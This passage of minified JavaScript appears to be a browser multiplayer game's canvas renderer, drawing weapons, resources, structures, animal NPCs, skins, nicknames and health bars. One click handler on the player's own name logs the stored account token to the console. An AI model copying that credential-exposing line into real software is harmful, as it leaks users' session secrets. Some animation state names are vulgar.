    J.beginPath(), J.arc(15, 0, 20, 0, 2 * Math.PI), J.fillStyle = Q, J.fill(), J.stroke(), J.beginPath(), J.moveTo(24, 10), J.arc(24, 10, 15, -Math.PI / 4, Math.PI / 4), J.closePath(), J.fillStyle = Y, J.fill(), J.stroke()
}

function b0(J, Q, Y = 100, $ = 4, H, F, G, q) {
    function K(P) {
        return Q.endsWith(P)
    }

    function B() {
        if (Q.startsWith("Gold")) J.fillStyle = j.gold; else if (Q.startsWith("Diamond")) J.fillStyle = j.diamond; else J.fillStyle = j.stone
    }

    if (J.save(), J.scale(Y, Y), J.lineWidth = $ / Y, J.strokeStyle = "#35354d", J.lineJoin = J.lineCap = "round", typeof Q == "string") {
        J.save();
        let P = 0.03333333333333333;
        if (J.scale(P, P), J.lineWidth /= P, Q === "Apple") H5(J); else if (Q === "Golden Apple") H5(J, j.gold, "#c99c2c"); else if (Q === "Cookie") J.beginPath(), J.arc(15, 0, 20, 0, 2 * Math.PI), J.fillStyle = "#e7c587", J.fill(), J.stroke(), J.beginPath(), E(J, 6, 0, 4), E(J, 24, 0, 4), E(J, 15, -9, 4), E(J, 15, 9, 4), J.fillStyle = "rgba(0,0,0,0.2)", J.fill(); else if (K("Sword")) J.beginPath(), J.rect(-6, -32, 12, 68), J.fillStyle = j.wood, J.fill(), J.stroke(), B(), J.beginPath(), J.moveTo(-10, 42), J.lineTo(-10, 90), J.lineTo(0, 105), J.lineTo(10, 90), J.lineTo(10, 42), J.fill(), J.stroke(), J.beginPath(), J.rect(-17, 32, 34, 10), J.fill(), J.stroke(); else if (K("Axe")) J.beginPath(), J.rect(-6, -32, 12, 94), J.fillStyle = j.wood, J.fill(), J.stroke(), J.beginPath(), J.rect(-10, 32, 35, 25), B(), J.fill(), J.stroke(); else if (K("Hammer")) J.beginPath(), J.rect(-6, -32, 12, 94), J.fillStyle = j.wood, J.fill(), J.stroke(), J.beginPath(), J.translate(0, 45), J.moveTo(-15, -12), J.lineTo(15, -12), J.lineTo(15, -15), J.lineTo(21, -15), J.lineTo(21, 15), J.lineTo(15, 15), J.lineTo(15, 12), J.lineTo(-15, 12), J.lineTo(-15, 15), J.lineTo(-21, 15), J.lineTo(-21, -15), J.lineTo(-15, -15), B(), J.fill(), J.stroke(); else if (K("Bat")) {
            let R = function (W, Z, L = 0) {
                J.save(), J.translate(W, Z), J.rotate(-Math.PI / 2 + L), J.beginPath(), J.moveTo(0, 14), J.lineTo(-4, 0), J.lineTo(4, 0), J.closePath(), J.restore(), J.stroke(), J.fill()
            };
            J.beginPath(), J.moveTo(-6, -24), J.lineTo(6, -24), J.lineTo(8, 90), J.bezierCurveTo(8, 100, -8, 100, -8, 90), J.closePath(), J.fillStyle = j.wood, J.fill(), J.stroke(), B(), J.lineWidth *= 2, R(6, 83, 0), R(5, 68, 0.05 * -Math.PI), R(-6, 83, Math.PI), R(-5, 68, 1.05 * Math.PI), J.beginPath()
        } else if (K("Musket")) J.beginPath(), J.rect(-10, -8, 31, 16), J.fillStyle = j.wood, J.fill(), J.stroke(), J.beginPath(), J.rect(29, -6, 80, 12), B(), J.fill(), J.stroke(), J.beginPath(), J.rect(12, -3, 10, 6), J.fill(), J.stroke(), J.beginPath(), J.rect(21, -8, 25, 16), J.fill(), J.stroke();
        J.restore()
    } else if (Q === V.wood) {
        if ($5(J, 1.4), F) J.fillStyle = "#b0d9d7"; else J.fillStyle = "#9cbc4d";
        J.fill(), J.stroke(), $5(J, 0.7), J.fillStyle = "hsla(0,0%,100%,0.2)", J.fill()
    } else if (Q === V.stone || Q === V.goldStone) {
        if (oQ(J, 1), Q === V.goldStone) J.fillStyle = j.gold; else J.fillStyle = j.stone;
        J.fill(), J.stroke(), oQ(J, 0.5), J.fillStyle = "hsla(0,0%,100%,0.2)", J.fill()
    } else if (Q === V.food) if (G) {
        J.beginPath();
        for (let P = 0; P < 20; P++) {
            let R = 2 * Math.PI * P / 20, W = P % 2 == 0 ? 1.3 : 0.5;
            J.lineTo(Math.cos(R) * W, Math.sin(R) * W)
        }
        J.fillStyle = J.strokeStyle, J.fill(), eQ(J, 1, 0.5, 10, 0.9), J.fillStyle = "#78ad4a", J.fill(), J.stroke(), eQ(J, 0.5, 0.5, 10, 0.8), J.fillStyle = "hsla(0,0%,100%,0.2)", J.fill()
    } else {
        if (eQ(J), F) J.fillStyle = "#b0d9d7"; else J.fillStyle = "#9cbc4d";
        if (J.fill(), J.stroke(), J.beginPath(), E(J, -0.3, 0.4, 0.2), E(J, 0.3, 0.3, 0.15), E(J, 0.3, -0.34, 0.17), E(J, -0.3, -0.3, 0.18), F) J.fillStyle = "#8b87cc"; else J.fillStyle = j.apple;
        J.fill(), J.stroke()
    } else if (Q === V.cannon) J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = "#d0b692", J.fill(), J.stroke(), J.fillStyle = j.stone, J.beginPath(), J.rect(0, -0.45, 1.2, 0.9), J.fill(), J.stroke(), J.beginPath(), J.arc(0, 0, 0.6, 0, 2 * Math.PI), J.fill(), J.stroke(); else if (Q === V.cannon2) J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = "#d0b692", J.fill(), J.stroke(), J.fillStyle = j.stone, J.beginPath(), J.rect(0, -0.3, 1.5, 0.6), J.fill(), J.stroke(), J.beginPath(), J.arc(0, 0, 0.5, 0, 2 * Math.PI), J.fill(), J.stroke(); else if (Q === V.cannon1) J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = "#d0b692", J.fill(), J.stroke(), J.fillStyle = j.stone, J.beginPath(), J.moveTo(0, -0.35), J.lineTo(1.2, -0.6), J.lineTo(1.2, 0.6), J.lineTo(0, 0.35), J.closePath(), J.fill(), J.stroke(), J.beginPath(), J.arc(0, 0, 0.6, 0, 2 * Math.PI), J.fill(), J.stroke(); else if (Q === V.boostPad) W5(J); else if (Q === V.boostPad1) W5(J, void 0, "#ff6bea"); else if (Q === V.teleporter) H6(J), J.beginPath(), E(J, 0, 0, 0.5), J.fillStyle = "#ff6b6b", J.fill(); else if (Q === V.trap) oQ(J, 1, 6, 0), J.fillStyle = j.wood, J.fill(), J.stroke(), oQ(J, 0.6, 6, 0), J.fillStyle = "rgba(0,0,0,0.3)", J.fill(), J.globalAlpha = 1; else if (Q === V.platform) {
        J.beginPath(), J.rect(-1, -1, 2, 2), J.fillStyle = "#d4d1a7", J.fill(), J.stroke(), J.beginPath();
        for (let P = 1; P < 4; P++) {
            let R = P / 4 * 2 - 1;
            J.moveTo(-1, R), J.lineTo(1, R)
        }
        J.stroke()
    } else if (Q === V.spike) gY(J); else if (Q === V.spike1) gY(J, "#ac5fc9", "#6a6a96"); else if (Q === V.spike2) gY(J, j.stone, j.apple, 16); else if (Q === V.windmill) hY(J); else if (Q === V.windmill1) hY(J, 6, void 0, 0.45, 2); else if (Q === V.windmill2) hY(J, 8, void 0, 0.35, 5); else if (Q === V.wall) vY(J); else if (Q === V.wall1) vY(J, 10, "#6a6a96"); else if (Q === V.wall2) vY(J, 14, "#5c5c8a"); else if (Q === V.blocker) J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = j.padBase, J.fill(), J.stroke(), J.rotate(Math.PI / 4), W6(J, 0.16, 0.5), J.fillStyle = J.strokeStyle = "#ff6b6b", J.fill(), J.stroke(); else if (Q === V.tnt) J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = j.padBase, J.fill(), J.stroke(), J.translate(0, -0.06), J.scale(0.9, 0.9), J.fillStyle = "#fff", J.beginPath(), J.arc(0, 0, 0.6, 0, 2 * Math.PI), J.arc(-0.25, 0, 0.2, 0, 2 * Math.PI), J.arc(0.25, 0, 0.2, 0, 2 * Math.PI), J.fill("evenodd"), J.beginPath(), J.rect(-0.25, 0.5, 0.5, 0.2), J.strokeStyle = J.fillStyle, J.fill(), J.stroke(); else if (Q === V.nuke) {
        J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = j.padBase, J.fill(), J.stroke(), J.fillStyle = "#ffde6b";
        let P = Math.PI / 3;
        for (let R = 0; R < 3; R++) J.save(), J.rotate(Math.PI + 2 * Math.PI * R / 3), J.beginPath(), J.moveTo(0, 0), J.arc(0, 0, 0.85, 0, P), J.lineTo(0, 0), J.closePath(), J.fill(), J.restore();
        J.beginPath(), J.arc(0, 0, 0.28, 0, 2 * Math.PI), J.fill(), J.lineWidth *= 1.5, J.strokeStyle = j.padBase, J.stroke()
    } else if (Q === V.landmine) {
        J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = j.padBase, J.fill(), J.stroke();
        for (let P = 0; P < 6; P++) J.save(), J.rotate(2 * Math.PI * P / 6), J.beginPath(), J.rect(0.8, -0.2, 0.4, 0.4), J.fill(), J.stroke(), J.restore();
        J.beginPath(), J.arc(0, 0, 0.45, 0, 2 * Math.PI), J.fillStyle = "#ff6b6b", J.fill(), J.stroke()
    } else if (Q === V.display) J.beginPath(), J.rect(-1, -1, 2, 2), J.fillStyle = j.padBase, J.fill(), J.stroke();
    J.restore()
}

function F5(J, Q) {
    var Y = parseInt(J.substring(1, 3), 16), $ = parseInt(J.substring(3, 5), 16), H = parseInt(J.substring(5, 7), 16);
    if ((Y = parseInt(Y * (100 + Q) / 100)) < 255) Y = Y; else Y = 255;
    if (($ = parseInt($ * (100 + Q) / 100)) < 255) $ = $; else $ = 255;
    if ((H = parseInt(H * (100 + Q) / 100)) < 255) H = H; else H = 255;
    return Y = Math.round(Y), $ = Math.round($), H = Math.round(H), "#" + (Y.toString(16).length == 1 ? "0" + Y.toString(16) : Y.toString(16)) + ($.toString(16).length == 1 ? "0" + $.toString(16) : $.toString(16)) + (H.toString(16).length == 1 ? "0" + H.toString(16) : H.toString(16))
}

function hY(J, Q = 4, Y = 1.35, $ = 0.5, H = 0) {
    let F = F5("#c5b467", H), G = F5("#d8c377", H);
    J.beginPath(), J.arc(0, 0, 1, 0, 2 * Math.PI), J.fillStyle = F, J.fill(), J.stroke(), J.save(), J.beginPath();
    for (let q = 0; q < Q; q++) J.rotate(2 * Math.PI / Q), J.rect(0, -$ / 2, Y, $);
    J.restore(), J.fillStyle = G, J.fill(), J.stroke(), J.beginPath(), J.arc(0, 0, 0.45, 0, 2 * Math.PI), J.fillStyle = F, J.fill(), J.stroke()
}

function H6(J, Q = j.padBase) {
    J.beginPath(), J.rect(-1, -1, 2, 2), J.fillStyle = Q, J.fill(), J.stroke()
}

function W5(J, Q, Y = "#ffde6b") {
    H6(J), J.beginPath(), J.moveTo(0.5, 0), J.lineTo(-0.5, 0.5), J.lineTo(-0.5, -0.5), J.closePath(), J.strokeStyle = J.fillStyle = Y, J.fill(), J.stroke()
}

function gY(J, Q = j.stone, Y = "#b38239", $ = 12) {
    J.lineWidth *= 2, J.beginPath();
    for (let F = 0; F < $; F++) {
        let G = F / $ * Math.PI * 2 + Math.PI / 6, q = F % 2 == 0 ? 1 : 0.6;
        J.lineTo(Math.cos(G) * q, Math.sin(G) * q)
    }

    function H(F = 1) {
        let G = 0.72 * F, q = $ / 2;
        J.beginPath();
        for (let K = 0; K < q; K++) {
            let B = K / q * Math.PI * 2 + Math.PI / q * 2;
            J.lineTo(Math.cos(B) * G, Math.sin(B) * G)
        }
        J.closePath()
    }

    J.closePath(), J.fillStyle = Q, J.stroke(), J.fill(), H(), J.fillStyle = Y, J.stroke(), J.fill(), H(0.5), J.fillStyle = "hsla(0,0%,100%,0.2)", J.fill()
}

function vY(J, Q = 8, Y = j.stone) {
    J.beginPath(), J.beginPath();
    for (let $ = 0; $ < Q; $++) {
        let H = $ / Q * Math.PI * 2;
        J.lineTo(1 * Math.cos(H), 1 * Math.sin(H))
    }
    J.closePath(), J.fillStyle = Y, J.fill(), J.stroke(), J.beginPath();
    for (let $ = 0; $ < Q; $++) {
        let H = $ / Q * Math.PI * 2;
        J.lineTo(0.6 * Math.cos(H), 0.6 * Math.sin(H))
    }
    J.closePath(), J.fillStyle = "hsla(0,0%,100%,0.2)", J.fill()
}

var JQ = document.createElement("canvas"), tJ = JQ.getContext("2d");
k.oncontextmenu = function () {
    return !1
};

function uY(J) {
    return J === A || a[J.id]
}

function F6(J) {
    let Q = OJ / 16, Y = Math.pow(0.8, Q);
    J.offsetX *= Y, J.offsetY *= Y;
    let $ = Math.pow(0.4, Q);
    J.iOffsetX += (J.offsetX - J.iOffsetX) * $, J.iOffsetY += (J.offsetY - J.iOffsetY) * $
}

function Z5(J) {
    J.fillStyle = "#ededed", J.beginPath(), J.arc(1, 0, 0.7, 0, 2 * Math.PI), J.fill(), J.stroke(), J.beginPath(), J.ellipse(1.5, 0, 0.25, 0.4, 0, 0, 2 * Math.PI), J.fillStyle = "#e7c7ce", J.fill(), J.stroke(), J.fillStyle = J.strokeStyle, J.beginPath(), E(J, 1.5, -0.17, 0.08), E(J, 1.5, 0.17, 0.08), E(J, 1, -0.2, 0.1), E(J, 1, 0.2, 0.1), J.fill(), J.fillStyle = "#ededed", J.beginPath(), E(J, 1.05, -0.2, 0.05), E(J, 1.05, 0.2, 0.05), J.fill(), J.fillStyle = J.strokeStyle, J.beginPath(), J.moveTo(0.3, 0), J.bezierCurveTo(0.1, -1.5, 2, -0.8, 0.3, 0), J.moveTo(0.3, 0), J.bezierCurveTo(0.1, 1.5, 2, 0.8, 0.3, 0), J.fill()
}

function U5(J) {
    J.fillStyle = j.bear, J.beginPath(), J.arc(1, 0, 0.7, 0, 2 * Math.PI), J.fill(), J.stroke(), J.fillStyle = "#ededed", J.beginPath(), J.ellipse(1.4, 0, 0.24, 0.21, 0, 2 * Math.PI, 0), J.fill(), J.fillStyle = J.strokeStyle, J.beginPath(), E(J, 1, -0.2, 0.12), E(J, 1, 0.2, 0.12), E(J, 1.36, 0, 0.1), J.fill(), J.fillStyle = "#ededed", J.beginPath(), E(J, 1.04, -0.2, 0.06), E(J, 1.04, 0.2, 0.06), J.fill(), J.fillStyle = J.strokeStyle, J.beginPath(), E(J, 0.42, -0.43, 0.25), E(J, 0.42, 0.43, 0.25), J.fillStyle = j.bear, J.fill(), J.stroke(), J.beginPath(), E(J, 0.49, -0.43, 0.13), E(J, 0.49, 0.43, 0.13), J.fillStyle = "#ededed", J.fill()
}

function V5(J) {
    let Q = j.pig1;
    J.fillStyle = Q, J.beginPath(), J.arc(1, 0, 0.7, 0, 2 * Math.PI), J.fill(), J.stroke(), J.beginPath(), J.ellipse(1.5, 0, 0.25, 0.35, 0, 0, 2 * Math.PI), J.fillStyle = "#e9afae", J.fill(), J.stroke(), J.fillStyle = J.strokeStyle, J.beginPath(), J.ellipse(1.5, -0.12, 0.1, 0.08, 0, 0, 2 * Math.PI), J.moveTo(1.5, 0.12), J.ellipse(1.5, 0.12, 0.1, 0.08, 0, 0, 2 * Math.PI), E(J, 1, -0.2, 0.1), E(J, 1, 0.2, 0.1), J.fill(), J.fillStyle = "#ededed", J.beginPath(), E(J, 1.05, -0.2, 0.05), E(J, 1.05, 0.2, 0.05), J.fill(), J.fillStyle = "#e9afae", J.beginPath(), J.moveTo(0.34, -0.2), J.bezierCurveTo(0.3, -1.4, 2, -0.6, 0.34, -0.2), J.moveTo(0.34, 0.2), J.bezierCurveTo(0.3, 1.4, 2, 0.6, 0.34, 0.2), J.fill(), J.stroke()
}

function B5(J) {
    J.fillStyle = "#adcf79", J.beginPath(), J.arc(0.7, 0, 0.5, 0, 2 * Math.PI), J.fill(), J.stroke(), J.beginPath(), J.moveTo(1, -0.22), J.quadraticCurveTo(1.9, 0, 1, 0.22), J.closePath(), J.fillStyle = "#ffc782", J.fill(), J.stroke(), J.fillStyle = J.strokeStyle, J.beginPath(), E(J, 0.73, -0.2, 0.11), E(J, 0.73, 0.2, 0.11), J.fill(), J.fillStyle = "#ededed", J.beginPath(), E(J, 0.785, -0.2, 0.06), E(J, 0.785, 0.2, 0.06), J.fill()
}

function N5(J, Q, Y = !1, $ = 8) {
    J.save(), J.beginPath();
    let H = -Math.sin(Date.now() / 600);
    if (Y) H = 0.3 * Math.abs(H) + 0.7;
    H *= 0.075;
    let F = -24, G = 0;
    J.lineTo(F, G);
    for (let q = 0; q < 20; q++) {
        let K = H * q * q / 5;
        F -= 3.5 * Math.cos(K), G -= 3.5 * Math.sin(K), J.lineTo(F, G)
    }
    J.lineWidth = $ + 8, J.strokeStyle = "#35354d", J.stroke(), J.lineWidth = $, J.strokeStyle = Q, J.stroke(), J.restore()
}

function W6(J, Q = 6, Y = 12) {
    J.beginPath(), J.moveTo(-Q, -Y), J.lineTo(Q, -Y), J.lineTo(Q, -Q), J.lineTo(Y, -Q), J.lineTo(Y, Q), J.lineTo(Q, Q), J.lineTo(Q, Y), J.lineTo(-Q, Y), J.lineTo(-Q, Q), J.lineTo(-Y, Q), J.lineTo(-Y, -Q), J.lineTo(-Q, -Q), J.closePath()
}

class CY extends w0 {
    constructor(J, Q = 0, Y = 0, $ = 0, H = 1, F, G, q, K) {
        super(J, V.player, Q, Y, F || 30, $);
        this.health = H, this.oHealth = this.nHealth = H, this.item = G || {}, this.color = q, this.nick = K, this.hitT = 1, this.isPlayer = !0, this.chat = null, this.chat = null, this.chatT = 0, this.chatTDir = 1, this.isClanLeader = !1, this.isSnow = this.isDesert = !1, this.offsetX = 0, this.offsetY = 0, this.iOffsetX = 0, this.iOffsetY = 0, this.lightMap = {}, this.interactionAlpha = 1, this.lastInteractionT = 1, this.isActualPlayer = !0, this.level = 0
    }

    getSkinName() {
        return this.skin && this.skin.name
    }

    setClan(J) {
        if (J > 0) this.clanName = FJ[J - 1].clanName; else this.clanName = null
    }

    ["update"]() {
        if (super.update(), F6(this), this.isSnow = this.y < b.snow, this.isDesert = this.y > b.desert, this.health = this.oHealth + (this.nHealth - this.oHealth) * this.T, this.item.isWeapon) this.hitT += OJ / this.item.reload * (this.item.animFactor || 1.25), this.hitT = Math.min(1, this.hitT); else this.hitT = 1;
        if (this.chat) {
            if (this.chatT += this.chatTDir * OJ / 200, this.chatT = Math.min(1, Math.max(0, this.chatT)), this.chatT === 0) this.chat = null
        }
        if (this.skin && this.skin.inv) if (this.lastInteractionT -= OJ / 3000, this.lastInteractionT = Math.max(0, this.lastInteractionT), this.lastInteractionT <= 0) this.interactionAlpha = 0; else this.interactionAlpha = 1; else this.interactionAlpha = 1
    }

    ["getScale"]() {
        return this.size / 30
    }

    ["drawNickAndHp"](J) {
        J.save(), J.translate(this.x, this.y), GY(this, J);
        let Q = this.interactionAlpha > 0;
        J.strokeStyle = "#35354d", J.fillStyle = "#fff", J.save(), J.textAlign = "center", J.textBaseline = "bottom", J.lineWidth = 5, J.font = "bolder 18px " + PJ, J.translate(0, -this.size - 20);
        let Y = this;
        if (this.username && Q && (J.fillStyle = uY(this) ? "#8ecc51" : "#cc5151", TJ(J, "@" + this.cleanedUsername, "bolder 11px " + PJ, 11, J.fillStyle, void 0, void 0, function () {
            let selfName = A ? YY(A.username || "") : "";
            let isSelfProfile = !!selfName && YY(Y.username || "") === selfName;
            if (isSelfProfile) console.log("[account token]", localStorage.playerId || S.token || "unavailable");
            q0(Y.username)
        }), J.translate(0, -13)), this.nick && Q && (TJ(J, this.nick, "bolder 18px " + PJ, 18, "#fff"), J.translate(0, -22)), this.clanName && Q) {
            if (uY(this)) J.fillStyle = "#8ecc51"; else J.fillStyle = "#cc5151";
            J.font = "bolder 14px " + PJ, J.lineWidth = 3;
            let $ = (this.isClanLeader ? "👑 " : "") + "[" + this.clanName + "]", H = this.clanName;
            TJ(J, $, J.font, 14, J.fillStyle, void 0, void 0, A && !A.clanName && function () {
                let F = FJ.findIndex((G) => G.clanName === H);
                if (F > -1) t5(F)
            }), J.translate(0, -16)
        }
        if (this.chat) {
            J.translate(0, -8), J.font = "normal 14px " + PJ;
            let $ = J.measureText(this.chat).width + 24, H = 26;
            J.save(), J.scale(this.chatT, this.chatT), J.fillStyle = "rgba(0, 0, 0, 0.2)", J.fillRect(-$ / 2, -H, $, H), J.translate(0, -3), TJ(J, this.chat, "normal 14px " + PJ, 14, "#fff"), J.restore()
        }
        if (J.restore(), Q) {
            if (J.beginPath(), J.translate(-30, this.size + 40), J.beginPath(), J.moveTo(0, 0), J.lineTo(60, 0), J.lineCap = "round", J.lineWidth = 12, J.stroke(), this.health > 0) {
                if (J.beginPath(), J.moveTo(0, 0), J.lineTo(this.health * 60, 0), J.lineWidth = 6, uY(this)) J.strokeStyle = "#8ecc51"; else J.strokeStyle = "#cc5151";
                J.stroke()
            }
            if (this.isActualPlayer) {
                if (J.translate(-4, 8), TJ(J, "lvl " + this.level, "bolder 12px " + PJ, 12, Z6(this.level), !0), IQ) J.translate(0, 14), TJ(J, "(" + Math.round(this.x) + "," + Math.round(this.y) + ")", "bolder 12px " + PJ, 12, "#fff", !0)
            }
        }
        J.restore()
    }

    ["drawOrig"](J) {
        let Q = this;
        if (J.lineWidth = 4, J.strokeStyle = "#35354d", J.lineJoin = J.lineCap = "round", !this.isActualPlayer) {
            if (J.save(), J.rotate(this.angle), this.origType === V.npcPig) J.save(), J.translate(0.5 * -this.size, 0), N5(J, j.pig1, !0, 6), J.restore();
            return jQ(J, this.origType, this.size, function (W) {
                if (W.scale(Q.size, Q.size), W.lineWidth /= Q.size, Q.origType === V.npcCow) W.fillStyle = "#ededed", W.beginPath(), W.ellipse(-0.1, 0, 1.2, 0.8, 0, 0, 2 * Math.PI, !1), W.fill(), W.stroke(), W.save(), W.clip(), W.beginPath(), E(W, -0.4, -0.4, 0.5), E(W, 0.3, 0.6, 0.35), E(W, -0.9, 0.6, 0.3), W.fillStyle = W.strokeStyle, W.fill(), W.restore(), Z5(W); else if (Q.origType === V.npcDuck) W.fillStyle = "#d3bb98", W.beginPath(), W.ellipse(-0.1, 0, 1, 0.8, 0, 0, 2 * Math.PI), W.fill(), W.stroke(), W.fillStyle = "#c29e89", W.beginPath(), W.arc(-1, 0, 0.3, 0, 2 * Math.PI), W.fill(), W.stroke(), W.beginPath(), W.ellipse(-0.08, -0.56, 0.6, 0.28, 0, 0, 2 * Math.PI), W.ellipse(-0.08, 0.56, 0.6, 0.28, 0, 0, 2 * Math.PI), W.fill(), W.stroke(), B5(W); else if (Q.origType === V.npcPig) W.fillStyle = j.pig1, W.beginPath(), W.ellipse(-0, 0, 1.1, 0.8, 0, 0, 2 * Math.PI, !1), W.fill(), W.stroke(), V5(W); else if (Q.origType === V.npcBear) W.fillStyle = j.bear1, W.beginPath(), W.arc(-1.25, 0, 0.3, 0, 2 * Math.PI), W.fill(), W.stroke(), W.fillStyle = j.bear, W.beginPath(), W.ellipse(-0.1, 0, 1.2, 0.95, 0, 0, 2 * Math.PI, !1), W.fill(), W.stroke(), U5(W)
            }, 2), void J.restore()
        }
        J.save();
        let Y = this.hitT, $ = (Y < 0.3 ? Y / 0.3 : 1 - (Y - 0.3) / 0.7) * -Math.PI * (this.hitObject ? 0.4 : 0.8),
            H = this.angle + $;
        J.rotate(H);
        let F = this.fucking && !LQ ? 4 * Math.sin(Date.now() / 40) : 0;
        J.translate(F, 0);
        let G = Math.PI / 180 * 40, q = 26 * Math.sin(G), K = 26 * Math.cos(G), B = this.skin && this.skin.name;
        if (B === "Tube") jQ(J, "skin_Tube", 30, function (W) {
            W.beginPath(), W.arc(0, 0, 50, 0, 2 * Math.PI), W.fillStyle = "#d9a954", W.fill("evenodd"), W.stroke();
            let Z = Math.PI / 6;
            for (let L = 0; L < 4; L++) W.save(), W.rotate(2 * Math.PI * L / 4), W.beginPath(), W.moveTo(0, 0), W.arc(0, 0, 48, 0, Z), W.lineTo(0, 0), W.closePath(), W.fillStyle = "#db695e", W.fill(), W.restore()
        }, 1); else if (B === "Tail") N5(J, this.color);
        let P = this.interactionAlpha > 0;
        if (this.wasVis = P, this.fucking && !LQ) J.beginPath(), J.moveTo(51, -8), J.arc(51, 0, 8, -Math.PI / 2, Math.PI / 2), R("#ffa6cf"), J.beginPath(), J.moveTo(0, -8), J.lineTo(51, -8), J.lineTo(51, 8), J.lineTo(0, 8), R();
        if (P) {
            !LQ && this.fucking || this.drinkingMilk || (this.item.isProj && (J.beginPath(), J.arc(40, 10, 10, 0, 2 * Math.PI), R(), J.beginPath(), J.arc(25, -10, 10, 0, 2 * Math.PI), R()), J.save(), this.item.placeBlock !== void 0 ? (J.translate(this.size + this.item.size, 0), dJ(J, this.item.placeBlock, this.item.size, !1, !1)) : (J.translate(K, 0), dJ(J, this.item.name, this.size, !1, !1, 1 + this.item.range)), J.restore());
            let W = this.drinkingMilk ? 15 + -7 * Math.abs(Math.sin(Date.now() / 200)) : 0;
            if ((!this.item.isProj || this.fucking || this.drinkingMilk) && (J.beginPath(), J.arc(W + K, q, 10, 0, 2 * Math.PI), R(), J.beginPath(), J.arc(W + K, -q, 10, 0, 2 * Math.PI), R()), B === "Mole" && (J.beginPath(), J.moveTo(26, -10), J.lineTo(45, 0), J.lineTo(26, 10), R(), J.beginPath(), J.arc(43, 0, 6, 0, 2 * Math.PI), R("#f76fbc")), this.drinkingMilk) J.save(), J.translate(W + 10, 0), J.beginPath(), J.moveTo(5, -6), J.lineTo(25, -12), J.lineTo(50, -12), J.bezierCurveTo(60, -12, 60, 12, 50, 12), J.lineTo(25, 12), J.lineTo(5, 6), J.bezierCurveTo(0, 10.2, 0, -10.2, 5, -6), J.closePath(), J.fillStyle = "#fff", J.fill(), J.stroke(), J.restore();
            if (!LQ && this.gettingFucked || this.pooping) {
                let Z = Math.sin(Date.now() / 400 % Math.PI / 2);
                if (this.pooping) {
                    let g = 1 - Math.max(0, (Z - 0.5) / 0.5), p = 10 * g, x = 6 * g;
                    J.save(), J.translate(-10 - 17 * Math.sin(Math.min(1, Z / 0.5) * Math.PI / 2), 0), J.globalAlpha = g, J.beginPath(), J.moveTo(0, x), J.bezierCurveTo(p, x, p, -x, 0, -x), J.bezierCurveTo(-p, -x, -p, x, 0, x), R("#a1522d"), J.restore()
                }
                let L = 13, T = 26 * (0.5 + (this.pooping ? 0.05 * -Math.sin(Z * Math.PI) : 0));
                J.beginPath(), J.arc(0, 0, 26, -Math.PI / 2, Math.PI / 2), J.lineTo(-T, 26), J.ellipse(-T, 26 - T, L, T, 0, Math.PI / 2, 3 * Math.PI / 2), J.ellipse(-T, -(26 - T), L, T, 0, Math.PI / 2, 3 * Math.PI / 2), J.closePath(), R()
            } else J.beginPath(), J.arc(0, 0, 26, 0, 2 * Math.PI), R();
            if (B === "Mole") J.fillStyle = "#fff", J.beginPath(), J.arc(10, -9.5, 6, 0, 2 * Math.PI), J.fill(), J.stroke(), J.beginPath(), J.arc(10, 9.5, 6, 0, 2 * Math.PI), J.fill(), J.stroke()
        }
        if (J.restore(), B === "Eye") {
            J.save(), J.translate(Math.cos(H) * F, Math.sin(H) * F), J.beginPath(), J.moveTo(-20, 0), J.quadraticCurveTo(0, 20, 20, 0);
            let W = Date.now() / 3000 % 1;
            J.quadraticCurveTo(0, (W > 0.9 ? 40 * Math.sin((W - 0.9) / 0.1 * Math.PI) : 0) - 20, -20, 0), R("#fff"), J.clip(), J.beginPath(), J.arc(3 * Math.cos(this.angle), Math.sin(this.angle), 8, 0, 2 * Math.PI), R("#35354d"), J.restore()
        }

        function R(W, Z) {
            if (J.fillStyle = W || Q.color, J.fill(), Z || Q.spawnImmunity) {
                let L = 0.4 * (0.5 * Math.sin(Date.now() / 50) + 0.5);
                J.fillStyle = "hsla(0, 0%, 100%, " + L + ")", J.fill()
            }
            J.stroke()
        }

        if (J.save(), J.translate(this.iOffsetX, this.iOffsetY), J.rotate(H), J.translate(F, 0), B === "Bush") dJ(J, V.food, 35, this.isSnow, this.isDesert); else if (B === "EMP") J.beginPath(), J.arc(0, 0, 10, 0, 2 * Math.PI), R(j.apple, this.empBlink); else if (B === "Medic") W6(J), R(j.apple, this.health !== 1); else if (B === "Tree") dJ(J, V.wood, 35, this.isSnow, this.isDesert); else if (B === "Stone") dJ(J, V.stone, 45, this.isSnow, this.isDesert); else if (B === "Cow" || B === "Piggy" || B === "Bear") jQ(J, "skin_" + B, this.size, function (W) {
            W.save();
            let Z = 1.25 * Q.size;
            if (W.scale(Z, Z), W.translate(-1, 0), W.lineWidth /= Z, B === "Piggy") V5(W); else if (B === "Bear") U5(W); else Z5(W);
            W.restore()
        }, 1); else if (B === "Duck") jQ(J, "skin_Duck", this.size, function (W) {
            W.save();
            let Z = 1.75 * Q.size;
            W.scale(Z, Z), W.translate(-0.7, 0), W.lineWidth /= Z, B5(W), W.restore()
        }, 1);
        J.restore()
    }

    ["renderToTempCanvas"](J, Q = !1) {
        let Y = 13 * this.size, $ = Math.round(Q || window.devicePixelRatio * Y * MJ), H = $ / 2;
        if (JQ.s !== $) JQ.width = JQ.height = $, JQ.s = $; else tJ.clearRect(0, 0, $, $);
        tJ.save(), tJ.translate(H, H);
        let F = $ / Y;
        tJ.scale(F, F), this.drawOrig(tJ), tJ.restore(), v8(J, JQ, -Y / 2, -Y / 2, Y, Y)
    }

    ["draw"](J) {
        let Q = this.skin && this.skin.name === "Pixel";
        if (J.save(), J.translate(this.x, this.y), GY(this, J), this.isDead) this.interactionAlpha = 1, this.renderToTempCanvas(J); else if (Q) J.imageSmoothingEnabled = !1, this.renderToTempCanvas(J, 36); else if (this.isUnderground) J.globalAlpha = 0.3, this.renderToTempCanvas(J); else this.drawOrig(J);
        J.restore()
    }
}

function Z6(J) {
    return J < 10 ? "#fff" : J < 50 ? "#63baff" : J < 100 ? "#ef91ff" : J < 150 ? "#ffd66f" : J < 200 ? "#ff7d7d" : "hsl(" + 360 * (0.5 * Math.sin(Date.now() / 400) + 0.5) + ",100%, 75%)"
}

